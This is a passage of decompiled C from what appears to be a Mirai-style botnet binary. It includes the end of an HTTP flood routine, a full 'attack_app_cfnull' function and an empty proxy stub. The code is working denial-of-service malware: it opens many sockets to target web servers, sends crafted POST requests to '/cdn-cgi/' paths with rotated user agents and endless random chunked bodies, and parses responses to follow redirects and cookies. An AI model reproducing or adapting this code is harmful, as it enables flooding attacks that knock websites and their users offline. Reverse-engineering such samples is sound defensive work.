                                         );
                  if (iVar30 != -1) {
                    if (1 < iVar30) {
                      iVar30 = iVar30 + -2;
                    }
                    abStack_282c[iVar30 + iVar10 + -4] = 0;
                    uVar19 = util_atoi(abStack_282c + iVar10 + -4,10);
                    *(undefined4 *)(iVar5 + 0x3a3) = uVar19;
                  }
                }
                iVar10 = 0;
LAB_00012cd0:
                do {
                  uVar19 = table_retrieve_val(0x27,0);
                  iVar30 = util_stristr(abStack_282c + iVar10 + -4,sVar16,uVar19);
                  if ((iVar30 == -1) || (4 < *(int *)(iVar5 + 0x3a7))) goto LAB_000130c8;
                  uVar19 = table_retrieve_val(0x27,0);
                  iVar30 = util_stristr(abStack_282c + iVar10 + -4,sVar16,uVar19);
                  iVar18 = sVar16 - iVar10;
                  iVar27 = iVar10 + iVar30;
                  if (abStack_282c[iVar10 + iVar30 + -4] == 0x20) {
                    iVar30 = iVar30 + 1;
                    iVar27 = iVar10 + iVar30;
                  }
                  iVar10 = iVar27;
                  iVar18 = iVar18 - iVar30;
                  pbVar25 = abStack_282c + iVar10 + -4;
                  iVar30 = util_memsearch(pbVar25,iVar18,&DAT_0007d1a0,2);
                  if (iVar30 != -1) {
                    if (1 < iVar30) {
                      iVar30 = iVar30 + -2;
                    }
                    iVar27 = util_memsearch(pbVar25,iVar18,&DAT_0007d1bc,1);
                    if (0 < iVar27) {
                      iVar30 = util_memsearch(pbVar25,iVar18,&DAT_0007d1bc,1);
                      iVar30 = iVar30 + -1;
                    }
                    local_5154 = (byte *)0x0;
                    abStack_282c[iVar30 + iVar10 + -4] = 0;
                    while( true ) {
                      iVar30 = util_strlen(pbVar25);
                      pbVar26 = local_5154;
                      if (iVar30 <= (int)local_5154) break;
                      if (local_5154[(int)pbVar25] == 0x3d) goto LAB_00012e04;
                      local_5154 = local_5154 + 1;
                    }
                    if (local_5154[(int)pbVar25] == 0x3d) {
LAB_00012e04:
                      local_5154 = (byte *)0x0;
                      if (0 < *(int *)(iVar5 + 0x3a7)) {
                        do {
                          iVar30 = util_strncmp(pbVar25,iVar7 + (int)local_5154 * 0x80 + 0x5c0,
                                                pbVar26);
                          if (iVar30 != 0) goto LAB_00012cd0;
                          local_5154 = local_5154 + 1;
                        } while ((int)local_5154 < *(int *)(iVar5 + 0x3a7));
                      }
                      iVar30 = util_strlen(pbVar25);
                      if (iVar30 < 0x80) {
                        util_strcpy(iVar7 + *(int *)(iVar5 + 0x3a7) * 0x80 + 0x5c0,pbVar25);
                        *(int *)(iVar5 + 0x3a7) = *(int *)(iVar5 + 0x3a7) + 1;
                      }
                    }
                  }
                } while( true );
              }
            }
            else if (cVar1 == '\a') {
              piVar15 = __errno_location();
              pvVar28 = (void *)(iVar5 + 0x62f);
              while( true ) {
                iVar10 = *(int *)(iVar5 + 0x62b);
                if (iVar10 == 0x400) {
                  memmove(pvVar28,(void *)(iVar5 + 0x66f),0x3c0);
                  iVar10 = 0x3c0;
                  sVar12 = 0x40;
                  *(undefined4 *)(iVar5 + 0x62b) = 0x3c0;
                }
                else {
                  sVar12 = 0x400 - iVar10;
                }
                iVar30 = *(int *)(iVar5 + -0x215);
                *piVar15 = 0;
                sVar16 = recv(iVar30,(void *)((int)pvVar28 + iVar10),sVar12,0x4000);
                if (sVar16 == 0) {
                  *piVar15 = 0x68;
                  goto LAB_00012848;
                }
                if (sVar16 == -1) break;
                *(time_t *)(iVar5 + -0x20d) = tVar14;
                *(int *)(iVar5 + 0x62b) = *(int *)(iVar5 + 0x62b) + sVar16;
                do {
                  sVar12 = *(size_t *)(iVar5 + 0x3a3);
                  while( true ) {
                    if ((int)sVar12 < 1) {
                      sVar17 = sVar12;
                      if (sVar12 != 0) goto LAB_00012fb8;
                    }
                    else {
                      sVar22 = *(size_t *)(iVar5 + 0x62b);
                      sVar17 = sVar22;
                      if ((int)sVar12 <= (int)sVar22) {
                        sVar17 = sVar12;
                      }
                      iVar10 = sVar12 - sVar17;
                      *(int *)(iVar5 + 0x3a3) = iVar10;
                      if (*(int *)(iVar5 + 0x397) == 1) {
                        uVar19 = table_retrieve_val(0x24,0);
                        iVar10 = util_memsearch(pvVar28,sVar22,uVar19,0xb);
                        if (iVar10 != -1) {
                          uVar29 = *(undefined4 *)(iVar5 + 0x62b);
                          uVar19 = table_retrieve_val(0x24,0);
                          iVar10 = util_memsearch(pvVar28,uVar29,uVar19,0xb);
                          iVar27 = iVar7 + iVar10 + 0x844;
                          iVar30 = util_memsearch(iVar27,*(int *)(iVar5 + 0x62b) - iVar10,"\'",1);
                          *(undefined1 *)(iVar7 + iVar10 + iVar30 + 0x843) = 0;
                          if ((*(int *)(iVar5 + 0x3a7) < 5) &&
                             (iVar18 = util_strlen(iVar27), iVar18 < 0x80)) {
                            util_strcpy(iVar7 + *(int *)(iVar5 + 0x3a7) * 0x80 + 0x5c0,iVar27);
                            iVar18 = iVar7 + *(int *)(iVar5 + 0x3a7) * 0x80 + 0x5c0;
                            iVar27 = util_strlen(iVar18);
                            iVar10 = iVar30 + 3 + iVar10;
                            util_strcpy(iVar18 + iVar27,"=");
                            iVar27 = iVar7 + iVar10 + 0x844;
                            iVar30 = util_memsearch(iVar27,*(int *)(iVar5 + 0x62b) - iVar10,"\'",1);
                            *(undefined1 *)(iVar7 + iVar10 + iVar30 + 0x843) = 0;
                            iVar10 = iVar7 + *(int *)(iVar5 + 0x3a7) * 0x80 + 0x5c0;
                            iVar7 = util_strlen(iVar10);
                            util_strcpy(iVar10 + iVar7,iVar27);
                            *(int *)(iVar5 + 0x3a7) = *(int *)(iVar5 + 0x3a7) + 1;
                          }
                          *(undefined4 *)(iVar5 + 0x3a3) = 0xffffffff;
                          *(undefined1 *)(iVar5 + -0x211) = 10;
                          goto LAB_000121c8;
                        }
                        iVar10 = *(int *)(iVar5 + 0x3a3);
                      }
                      if (iVar10 != 0) goto LAB_00012f28;
                    }
                    if (*(int *)(iVar5 + 0x39f) == 1) break;
                    sVar12 = *(int *)(iVar5 + 0x62b) - sVar17;
                    *(size_t *)(iVar5 + 0x3a3) = sVar12;
                    if (sVar12 == 0) goto LAB_000130b8;
                    if (sVar17 == 0) goto LAB_00012fb8;
                    *(size_t *)(iVar5 + 0x62b) = sVar12;
                    memmove(pvVar28,(void *)((int)pvVar28 + sVar17),sVar12);
                    *(undefined1 *)(iVar7 + sVar12 + 0x844) = 0;
                  }
                  iVar10 = util_memsearch(pvVar28,*(int *)(iVar5 + 0x62b),&DAT_0007d1a0,2);
                  if (iVar10 != -1) {
                    sVar17 = util_memsearch(pvVar28,*(undefined4 *)(iVar5 + 0x62b),&DAT_0007d1a0,2);
                    *(undefined1 *)(iVar7 + sVar17 + 0x842) = 0;
                    iVar10 = util_memsearch(pvVar28,sVar17,&DAT_0007d1bc,1);
                    if (iVar10 != -1) {
                      iVar10 = util_memsearch(pvVar28,sVar17,&DAT_0007d1bc,1);
                      *(undefined1 *)(iVar7 + iVar10 + 0x844) = 0;
                    }
                    iVar10 = util_atoi(pvVar28,0x10);
                    if (iVar10 == 0) {
LAB_000130b8:
                      *(undefined1 *)(iVar5 + -0x211) = 1;
                      goto LAB_000121c8;
                    }
                    *(int *)(iVar5 + 0x3a3) = iVar10 + 2;
                  }
LAB_00012f28:
                  if (sVar17 == 0) break;
                  sVar12 = *(int *)(iVar5 + 0x62b) - sVar17;
                  *(size_t *)(iVar5 + 0x62b) = sVar12;
                  memmove(pvVar28,(void *)((int)pvVar28 + sVar17),sVar12);
                  *(undefined1 *)(iVar7 + sVar12 + 0x844) = 0;
                } while (sVar12 != 0);
LAB_00012fb8:
                if (*(char *)(iVar5 + -0x211) != '\a') goto LAB_000121c8;
              }
              if (*piVar15 != 0xb) goto LAB_00012848;
            }
            else if (cVar1 == '\n') {
              piVar15 = __errno_location();
              while( true ) {
                *piVar15 = 0;
                sVar16 = recv(uVar13,&local_2830,0x2800,0x4000);
                if (sVar16 == 0) break;
                if (sVar16 == -1) {
                  if (*piVar15 != 0xb) goto LAB_00012848;
                  if (*(char *)(iVar5 + -0x211) != '\0') goto LAB_000131a8;
                  goto LAB_000121c8;
                }
                uVar13 = *(uint *)(iVar5 + -0x215);
              }
              *piVar15 = 0x68;
              goto LAB_00012848;
            }
          }
        }
        else {
          local_5150[0] = 0;
          local_5150[1] = 4;
          iVar10 = getsockopt(uVar13,1,4,local_5150,(socklen_t *)(local_5150 + 1));
          if (iVar10 == 0 && local_5150[0] == 0) {
            uVar13 = *(uint *)(iVar5 + -0x215);
            *(undefined1 *)(iVar5 + -0x211) = 4;
            goto LAB_00012188;
          }
LAB_00012848:
          close(*(int *)(iVar5 + -0x215));
          *(undefined1 *)(iVar5 + -0x211) = 0;
          *(undefined4 *)(iVar5 + -0x215) = 0xffffffff;
        }
      }
      goto LAB_000121c8;
    }
  }
  if (local_2c != *DAT_00012938) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return;
LAB_000130c8:
  uVar19 = table_retrieve_val(0x26,0);
  iVar7 = util_stristr(&local_2830,sVar16,uVar19);
  if (iVar7 != -1) {
    uVar19 = table_retrieve_val(0x26,0);
    iVar7 = util_stristr(&local_2830,sVar16,uVar19);
    if (abStack_282c[iVar7 + -4] == 0x20) {
      iVar7 = iVar7 + 1;
    }
    pbVar25 = abStack_282c + iVar7 + -4;
    iVar10 = util_memsearch(pbVar25,sVar16 - iVar7,&DAT_0007d1a0,2);
    if (iVar10 != -1) {
      if (1 < iVar10) {
        iVar10 = iVar10 + -2;
      }
      abStack_282c[iVar10 + iVar7 + -4] = 0;
      iVar30 = util_memsearch(pbVar25,iVar10 + 1,&DAT_0007d1c0,4);
      if (iVar30 == 4) {
        if (abStack_282c[iVar7] == 0x73) {
          iVar30 = 8;
        }
        else {
          iVar30 = 7;
        }
        memmove(pbVar25,pbVar25 + iVar30,(iVar10 + 1) - iVar30);
        local_5154 = (byte *)0x0;
        bVar20 = abStack_282c[iVar7 + -4];
        pbVar26 = local_5154;
        if (bVar20 != 0) {
          pbVar24 = pbVar25;
          do {
            if (bVar20 == 0x2f) {
              *pbVar24 = 0;
              pbVar26 = local_5154;
              if (bVar2) {
                local_5154 = local_5164;
                pbVar26 = local_5154;
              }
              break;
            }
            local_5164 = pbVar24 + (1 - (int)pbVar25);
            pbVar24 = pbVar24 + 1;
            bVar20 = *pbVar24;
            bVar2 = true;
            pbVar26 = local_5164;
          } while (bVar20 != 0);
        }
        local_5154 = pbVar26;
        iVar7 = util_strlen(pbVar25);
        if ((0 < iVar7) && (iVar7 = util_strlen(pbVar25), iVar7 < 0x80)) {
          util_strcpy(iVar5 + 0x100,pbVar25);
        }
        iVar7 = util_strlen(pbVar25 + (int)(local_5154 + 1));
        if (iVar7 < 0x100) {
          util_zero(iVar5,0xff);
          iVar7 = util_strlen(pbVar25 + (int)(local_5154 + 1));
          if (0 < iVar7) goto LAB_00013638;
        }
      }
      else if (abStack_282c[iVar7 + -4] == 0x2f) {
        util_zero(iVar5,0xff);
        iVar7 = util_strlen(pbVar25 + (int)(local_5154 + 1));
        if ((0 < iVar7) && (iVar7 = util_strlen(pbVar25 + (int)(local_5154 + 1)), iVar7 < 0x100)) {
LAB_00013638:
          util_strcpy(iVar5,pbVar25 + (int)(local_5154 + 1));
        }
      }
LAB_000131a8:
      *(undefined1 *)(iVar5 + -0x211) = 1;
      goto LAB_000121c8;
    }
  }
  uVar19 = table_retrieve_val(0x25,0);
  iVar7 = util_stristr(&local_2830,sVar16,uVar19);
  if (iVar7 != -1) {
    uVar19 = table_retrieve_val(0x25,0);
    iVar7 = util_stristr(&local_2830,sVar16,uVar19);
    if (abStack_282c[iVar7 + -4] == 0x20) {
      iVar7 = iVar7 + 1;
    }
    pbVar25 = abStack_282c + iVar7 + -4;
    iVar10 = util_memsearch(pbVar25,sVar16 - iVar7,&DAT_0007d1a0,2);
    if (iVar10 != -1) {
      if (1 < iVar10) {
        iVar10 = iVar10 + -2;
      }
      local_5154 = (byte *)0x0;
      abStack_282c[iVar10 + iVar7 + -4] = 0;
      uVar13 = (uint)abStack_282c[iVar7 + -4];
      pbVar26 = pbVar25;
      if (uVar13 - 0x30 < 10) {
        pbVar24 = abStack_282c + iVar7 + -3;
        pbVar3 = (byte *)0x1;
        do {
          local_5154 = pbVar3;
          pbVar26 = pbVar24;
          uVar13 = (uint)*pbVar26;
          pbVar24 = pbVar26 + 1;
          pbVar3 = local_5154 + 1;
        } while (uVar13 - 0x30 < 10);
      }
      if (uVar13 != 0) {
        pbVar24 = local_5154 + 1;
        *pbVar26 = 0;
        if (pbVar25[(int)pbVar24] == 0x20) {
          pbVar24 = local_5154 + 2;
        }
        local_5154 = pbVar24;
        uVar19 = util_strlen(pbVar25 + (int)pbVar24);
        iVar7 = util_stristr(pbVar25 + (int)pbVar24,uVar19,&DAT_0007d1c8);
        if (iVar7 != -1) {
          pbVar26 = pbVar25 + (int)local_5154;
          uVar19 = util_strlen(pbVar26);
          iVar7 = util_stristr(pbVar26,uVar19,&DAT_0007d1c8);
          local_5154 = local_5154 + iVar7;
        }
        if (pbVar25[(int)local_5154] == 0x22) {
          local_5154 = local_5154 + 1;
          iVar7 = util_strlen(pbVar25 + (int)local_5154);
          if ((pbVar25 + iVar7 + (int)local_5154)[-1] == 0x22) {
            iVar7 = util_strlen(pbVar25 + (int)local_5154);
            (pbVar25 + iVar7 + (int)local_5154)[-1] = 0;
          }
        }
        iVar7 = util_atoi(pbVar25,10);
        if (iVar7 - 1U < 9) {
          while (uVar13 = time((time_t *)0x0), uVar13 < (uint)(tVar14 + iVar7)) {
            sleep(1);
          }
        }
        pbVar26 = local_5154;
        pbVar24 = pbVar25 + (int)local_5154;
        uVar19 = util_strlen(pbVar24);
        iVar7 = util_stristr(pbVar24,uVar19,&DAT_0007d1c0);
        if (iVar7 == 4) {
          local_5154 = (byte *)0x7;
          if (pbVar24[4] == 0x73) {
            local_5154 = (byte *)0x8;
          }
          memmove(pbVar24,pbVar24 + (int)local_5154,(iVar10 + 1) - (int)local_5154);
          bVar20 = pbVar25[(int)pbVar26];
          local_5154 = (byte *)0x0;
          pbVar25 = local_5154;
          if (bVar20 != 0) {
            pbVar26 = pbVar24;
            do {
              if (bVar20 == 0x2f) {
                *pbVar26 = 0;
                pbVar25 = local_5154;
                if (bVar2) {
                  local_5154 = local_5160;
                  pbVar25 = local_5154;
                }
                break;
              }
              local_5160 = pbVar26 + (1 - (int)pbVar24);
              pbVar26 = pbVar26 + 1;
              bVar20 = *pbVar26;
              bVar2 = true;
              pbVar25 = local_5160;
            } while (bVar20 != 0);
          }
          local_5154 = pbVar25;
          iVar7 = util_strlen(pbVar24);
          if ((0 < iVar7) && (iVar7 = util_strlen(pbVar24), iVar7 < 0x80)) {
            util_strcpy(iVar5 + 0x100,pbVar24);
          }
LAB_000137a4:
          iVar7 = util_strlen(pbVar24 + (int)(local_5154 + 1));
          if (iVar7 < 0x100) {
            util_zero(iVar5,0xff);
            iVar7 = util_strlen(pbVar24 + (int)(local_5154 + 1));
            if (0 < iVar7) {
              util_strcpy(iVar5,pbVar24 + (int)(local_5154 + 1));
            }
          }
        }
        else if (pbVar25[(int)pbVar26] == 0x2f) goto LAB_000137a4;
        *(undefined4 *)(iVar5 + 0x382) = DAT_0007d174;
        *(undefined1 *)(iVar5 + -0x211) = 10;
        goto LAB_000121c8;
      }
    }
  }
  iVar7 = util_memsearch(&local_2830,sVar16,&DAT_0007d1b4,4);
  iVar10 = util_strcmp(iVar5 + 0x382,&DAT_0007d1d0);
  if ((iVar10 == 0) && (iVar10 = util_strcmp(iVar5 + 0x382,&DAT_0007d174), iVar10 == 0)) {
    if (iVar7 < sVar16) {
      uVar21 = 10;
    }
    else {
      uVar21 = 1;
    }
  }
  else {
    uVar21 = 7;
  }
  *(undefined1 *)(iVar5 + -0x211) = uVar21;
  __recv_chk(*(undefined4 *)(iVar5 + -0x215),&local_2830,iVar7,0x2801,0x4000);
LAB_000121c8:
  iVar6 = iVar6 + 1;
  iVar5 = iVar5 + 0xc44;
  if ((int)__nmemb <= iVar6) goto LAB_00012014;
  goto LAB_000121e0;
}

// ---------------------------------------------------------
// Function: attack_app_cfnull @ 000138dc
// ---------------------------------------------------------

void attack_app_cfnull(undefined4 param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  int iVar2;
  size_t sVar3;
  int iVar4;
  void *pvVar5;
  uint uVar6;
  time_t tVar7;
  size_t sVar8;
  ssize_t sVar9;
  undefined4 uVar10;
  int extraout_r1;
  uint uVar11;
  int iVar12;
  void *pvVar13;
  int iVar14;
  size_t __nmemb;
  undefined4 local_2954;
  int local_2950 [2];
  timeval local_2948;
  sockaddr local_2940;
  fd_set fStack_2930;
  fd_set fStack_28b0;
  uint local_2830;
  undefined4 local_282c;
  undefined1 auStack_2828 [10236];
  int local_2c;
  
  local_2c = *DAT_00014324;
  iVar2 = attack_get_opt_str(param_3,param_4,8,0);
  sVar3 = attack_get_opt_int(param_3,param_4,0x18,1);
  if ((iVar2 == 0) || (iVar4 = util_strlen(iVar2), 0x7f < iVar4)) {
    if (local_2c != *DAT_00014324) {
                    /* WARNING: Subroutine does not return */
      __stack_chk_fail();
    }
    return;
  }
  __nmemb = sVar3;
  if (0xff < (int)sVar3) {
    __nmemb = 0x100;
  }
  pvVar5 = calloc(__nmemb,0x29c);
  if (0 < (int)sVar3) {
    iVar12 = 0;
    iVar4 = (int)pvVar5 + 0x214;
    do {
      *(undefined4 *)(iVar4 + -0x214) = 0xffffffff;
      *(undefined1 *)(iVar4 + -0x210) = 0;
      __aeabi_idivmod(iVar12,param_1);
      iVar14 = extraout_r1 * 0x18 + param_2;
      *(undefined4 *)(iVar4 + -0x204) = *(undefined4 *)(iVar14 + 0x10);
      util_strcpy(iVar4,iVar2);
      if (*(byte *)(iVar14 + 0x14) < 0x20) {
        uVar11 = *(uint *)(iVar14 + 0x10);
        uVar6 = rand_next();
        uVar6 = (uVar11 << 0x18 | (uVar11 >> 8 & 0xff) << 0x10 | (uVar11 >> 0x10 & 0xff) << 8 |
                uVar11 >> 0x18) + (uVar6 >> *(sbyte *)(iVar14 + 0x14));
        *(uint *)(iVar4 + -0x204) =
             uVar6 * 0x1000000 | (uVar6 >> 8 & 0xff) << 0x10 | (uVar6 >> 0x10 & 0xff) << 8 |
             uVar6 >> 0x18;
      }
      uVar6 = rand_next();
      iVar14 = iVar4 + -0x200;
      switch(uVar6 - (((uint)((ulonglong)uVar6 * 0xcccccccd >> 0x20) & 0xfffffffc) + uVar6 / 5)) {
      case 1:
        table_unlock_val(0x30);
        uVar10 = table_retrieve_val(0x30,0);
        util_strcpy(iVar14,uVar10);
        table_lock_val(0x30);
        break;
      case 2:
        table_unlock_val(0x31);
        uVar10 = table_retrieve_val(0x31,0);
        util_strcpy(iVar14,uVar10);
        table_lock_val(0x31);
        break;
      case 3:
        table_unlock_val(0x32);
        uVar10 = table_retrieve_val(0x32,0);
        util_strcpy(iVar14,uVar10);
        table_lock_val(0x32);
        break;
      case 4:
        table_unlock_val(0x33);
        uVar10 = table_retrieve_val(0x33,0);
        util_strcpy(iVar14,uVar10);
        table_lock_val(0x33);
        break;
      default:
        table_unlock_val(0x2f);
        uVar10 = table_retrieve_val(0x2f,0);
        util_strcpy(iVar14,uVar10);
        table_lock_val(0x2f);
      }
      iVar12 = iVar12 + 1;
      iVar4 = iVar4 + 0x29c;
    } while (iVar12 < (int)__nmemb);
  }
  do {
    do {
      do {
        do {
          tVar7 = time((time_t *)0x0);
          memset(&fStack_2930,0,0x80);
          memset(&fStack_28b0,0,0x80);
        } while ((int)sVar3 < 1);
        iVar12 = 0;
        iVar4 = 0;
        iVar2 = (int)pvVar5 + 0x14;
        do {
          cVar1 = *(char *)(iVar2 + -0x10);
          if (cVar1 == '\x01') {
            *(undefined1 *)(iVar2 + -0x10) = 0;
LAB_00013c64:
            local_2940.sa_family = 0;
            local_2940.sa_data[0] = '\0';
            local_2940.sa_data[1] = '\0';
            local_2940.sa_data[2] = '\0';
            local_2940.sa_data[3] = '\0';
            local_2940.sa_data[4] = '\0';
            local_2940.sa_data[5] = '\0';
            local_2940.sa_data[6] = '\0';
            local_2940.sa_data[7] = '\0';
            local_2940.sa_data[8] = '\0';
            local_2940.sa_data[9] = '\0';
            local_2940.sa_data[10] = '\0';
            local_2940.sa_data[0xb] = '\0';
            local_2940.sa_data[0xc] = '\0';
            local_2940.sa_data[0xd] = '\0';
            if (*(int *)(iVar2 + -0x14) != -1) {
              close(*(int *)(iVar2 + -0x14));
            }
            iVar14 = socket(2,1,0);
            *(int *)(iVar2 + -0x14) = iVar14;
            if (iVar14 != -1) {
              uVar6 = fcntl(iVar14,3,0);
              fcntl(iVar14,4,uVar6 | 0x800);
              local_2954 = 0xffff;
              setsockopt(*(int *)(iVar2 + -0x14),0,8,&local_2954,4);
              local_2940.sa_data._2_4_ = *(undefined4 *)(iVar2 + -4);
              local_2940.sa_family = 2;
              local_2940.sa_data[0] = '\0';
              local_2940.sa_data[1] = 'P';
              *(time_t *)(iVar2 + -0xc) = tVar7;
              *(undefined1 *)(iVar2 + -0x10) = 2;
              connect(*(int *)(iVar2 + -0x14),&local_2940,0x10);
switchD_00013b10_caseD_9:
              iVar14 = *(int *)(iVar2 + -0x14);
LAB_00013d1c:
              iVar14 = __fdelt_chk(iVar14);
              uVar6 = *(uint *)(iVar2 + -0x14);
              if (iVar12 < (int)uVar6) {
                iVar12 = uVar6 + 1;
              }
              fStack_28b0.fds_bits[iVar14] = fStack_28b0.fds_bits[iVar14] | 1 << (uVar6 & 0x1f);
            }
          }
          else {
            if (cVar1 == '\0') goto LAB_00013c64;
            switch(cVar1) {
            case '\x02':
              iVar14 = *(int *)(iVar2 + -0x14);
              if (0x1e < (uint)(tVar7 - *(int *)(iVar2 + -0xc))) {
                *(undefined1 *)(iVar2 + -0x10) = 0;
                close(iVar14);
                *(undefined4 *)(iVar2 + -0x14) = 0xffffffff;
                break;
              }
              goto LAB_00013d1c;
            default:
              *(undefined1 *)(iVar2 + -0x10) = 0;
              close(*(int *)(iVar2 + -0x14));
              *(undefined4 *)(iVar2 + -0x14) = 0xffffffff;
              break;
            case '\x05':
              util_zero(&local_282c,0x2800);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,"POST /cdn-cgi/");
              iVar14 = util_strlen(&local_282c);
              rand_alphastr(auStack_2828 + iVar14 + -4,0x10);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4," HTTP/1.1\r\nUser-Agent: ");
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,iVar2);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,"\r\nHost: ");
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,iVar2 + 0x200);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,&DAT_0007d1a0);
              table_unlock_val(0x20);
              iVar14 = util_strlen(&local_282c);
              uVar10 = table_retrieve_val(0x20,0);
              util_strcpy(auStack_2828 + iVar14 + -4,uVar10);
              table_lock_val(0x20);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,&DAT_0007d1a0);
              table_unlock_val(0x21);
              iVar14 = util_strlen(&local_282c);
              uVar10 = table_retrieve_val(0x21,0);
              util_strcpy(auStack_2828 + iVar14 + -4,uVar10);
              table_lock_val(0x21);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,&DAT_0007d1a0);
              table_unlock_val(0x22);
              iVar14 = util_strlen(&local_282c);
              uVar10 = table_retrieve_val(0x22,0);
              util_strcpy(auStack_2828 + iVar14 + -4,uVar10);
              table_lock_val(0x22);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,&DAT_0007d1a0);
              table_unlock_val(0x23);
              iVar14 = util_strlen(&local_282c);
              uVar10 = table_retrieve_val(0x23,0);
              util_strcpy(auStack_2828 + iVar14 + -4,uVar10);
              table_lock_val(0x23);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,&DAT_0007d1a0);
              table_unlock_val(0x29);
              iVar14 = util_strlen(&local_282c);
              uVar10 = table_retrieve_val(0x29,0);
              util_strcpy(auStack_2828 + iVar14 + -4,uVar10);
              table_lock_val(0x29);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,&DAT_0007d178);
              table_unlock_val(0x2a);
              iVar14 = util_strlen(&local_282c);
              uVar10 = table_retrieve_val(0x2a,0);
              util_strcpy(auStack_2828 + iVar14 + -4,uVar10);
              table_lock_val(0x2a);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,&DAT_0007d1a0);
              iVar14 = util_strlen(&local_282c);
              util_strcpy(auStack_2828 + iVar14 + -4,&DAT_0007d1a0);
              iVar14 = *(int *)(iVar2 + -0x14);
              *(undefined4 *)(iVar2 + 0x284) = 0x5000000;
              sVar8 = util_strlen(&local_282c);
              send(iVar14,&local_282c,sVar8,0x4000);
              *(undefined1 *)(iVar2 + -0x10) = 8;
              *(time_t *)(iVar2 + -8) = tVar7;
              iVar14 = __fdelt_chk(*(undefined4 *)(iVar2 + -0x14));
              fStack_28b0.fds_bits[iVar14] =
                   fStack_28b0.fds_bits[iVar14] | 1 << (*(uint *)(iVar2 + -0x14) & 0x1f);
              iVar14 = __fdelt_chk();
              uVar6 = *(uint *)(iVar2 + -0x14);
              if (iVar12 < (int)uVar6) {
                iVar12 = uVar6 + 1;
              }
              fStack_2930.fds_bits[iVar14] = fStack_2930.fds_bits[iVar14] | 1 << (uVar6 & 0x1f);
              break;
            case '\b':
              local_282c = 0;
              memset(auStack_2828,0,0x3fd);
              util_zero(&local_282c,0x401);
              rand_alphastr(&local_282c,0x400);
              uVar6 = *(uint *)(iVar2 + 0x284);
              if ((int)uVar6 < 1) {
                send(*(int *)(iVar2 + -0x14),&DAT_0007d1e8,3,0x4000);
                uVar6 = *(uint *)(iVar2 + -0x14);
              }
              else {
                if ((int)uVar6 < 0x400) {
                  auStack_2828[uVar6 - 4] = 0;
                }
                else if ((uVar6 & 0x3ff) == 0) {
                  local_2830 = uVar6 & 0x3ff;
                  util_zero(&local_2830,4);
                  util_itoa(0x400,0x10,&local_2830);
                  iVar14 = *(int *)(iVar2 + -0x14);
                  sVar8 = util_strlen(&local_2830);
                  send(iVar14,&local_2830,sVar8,0x4000);
                  send(*(int *)(iVar2 + -0x14),&DAT_0007d1a0,2,0x4000);
                }
                iVar14 = *(int *)(iVar2 + -0x14);
                sVar8 = util_strlen(&local_282c);
                sVar9 = send(iVar14,&local_282c,sVar8,0x4000);
                if (sVar9 == -1) {
                  *(undefined1 *)(iVar2 + -0x10) = 1;
                  break;
                }
                iVar14 = util_strlen(&local_282c);
                if (iVar14 != sVar9) {
                  *(undefined1 *)(iVar2 + -0x10) = 9;
                }
                *(int *)(iVar2 + 0x284) = *(int *)(iVar2 + 0x284) - sVar9;
                iVar14 = __fdelt_chk(*(undefined4 *)(iVar2 + -0x14));
                uVar6 = *(uint *)(iVar2 + -0x14);
                fStack_28b0.fds_bits[iVar14] = fStack_28b0.fds_bits[iVar14] | 1 << (uVar6 & 0x1f);
              }
              *(time_t *)(iVar2 + -8) = tVar7;
              iVar14 = __fdelt_chk(uVar6);
              uVar6 = *(uint *)(iVar2 + -0x14);
              if (iVar12 < (int)uVar6) {
                iVar12 = uVar6 + 1;
              }
              fStack_2930.fds_bits[iVar14] = fStack_2930.fds_bits[iVar14] | 1 << (uVar6 & 0x1f);
              break;
            case '\t':
              goto switchD_00013b10_caseD_9;
            }
          }
          iVar4 = iVar4 + 1;
          iVar2 = iVar2 + 0x29c;
        } while (iVar4 < (int)__nmemb);
      } while (iVar12 == 0);
      local_2948.tv_usec = 0;
      local_2948.tv_sec = 1;
      iVar2 = select(iVar12,&fStack_2930,&fStack_28b0,(fd_set *)0x0,&local_2948);
      time((time_t *)0x0);
    } while (iVar2 < 1);
    iVar4 = 0;
    iVar2 = (int)pvVar5 + 4;
    pvVar13 = pvVar5;
    do {
      if (*(int *)(iVar2 + -4) != -1) {
        iVar12 = __fdelt_chk();
        uVar6 = *(uint *)(iVar2 + -4);
        if ((fStack_28b0.fds_bits[iVar12] & 1 << (uVar6 & 0x1f)) != 0) {
          if (*(char *)((int)pvVar13 + 4) == '\x02') {
            local_2950[0] = 0;
            local_2950[1] = 4;
            iVar12 = getsockopt(uVar6,1,4,local_2950,(socklen_t *)(local_2950 + 1));
            if (iVar12 != 0 || local_2950[0] != 0) {
              close(*(int *)(iVar2 + -4));
              *(undefined4 *)(iVar2 + -4) = 0xffffffff;
              *(undefined1 *)((int)pvVar13 + 4) = 0;
              goto LAB_00013bdc;
            }
            *(undefined1 *)((int)pvVar13 + 4) = 4;
            uVar6 = *(uint *)(iVar2 + -4);
          }
          else if (*(char *)((int)pvVar13 + 4) == '\t') {
            *(undefined1 *)((int)pvVar13 + 4) = 8;
          }
        }
        iVar12 = __fdelt_chk(uVar6);
        if ((fStack_2930.fds_bits[iVar12] & 1 << (*(uint *)(iVar2 + -4) & 0x1f)) != 0) {
          *(undefined1 *)((int)pvVar13 + 4) = 1;
        }
      }
LAB_00013bdc:
      iVar4 = iVar4 + 1;
      pvVar13 = (void *)((int)pvVar13 + 0x29c);
      iVar2 = iVar2 + 0x29c;
    } while (iVar4 < (int)__nmemb);
  } while( true );
}

// ---------------------------------------------------------
// Function: attack_app_proxy @ 00011c60
// ---------------------------------------------------------

void attack_app_proxy(void)

{
  return;
}

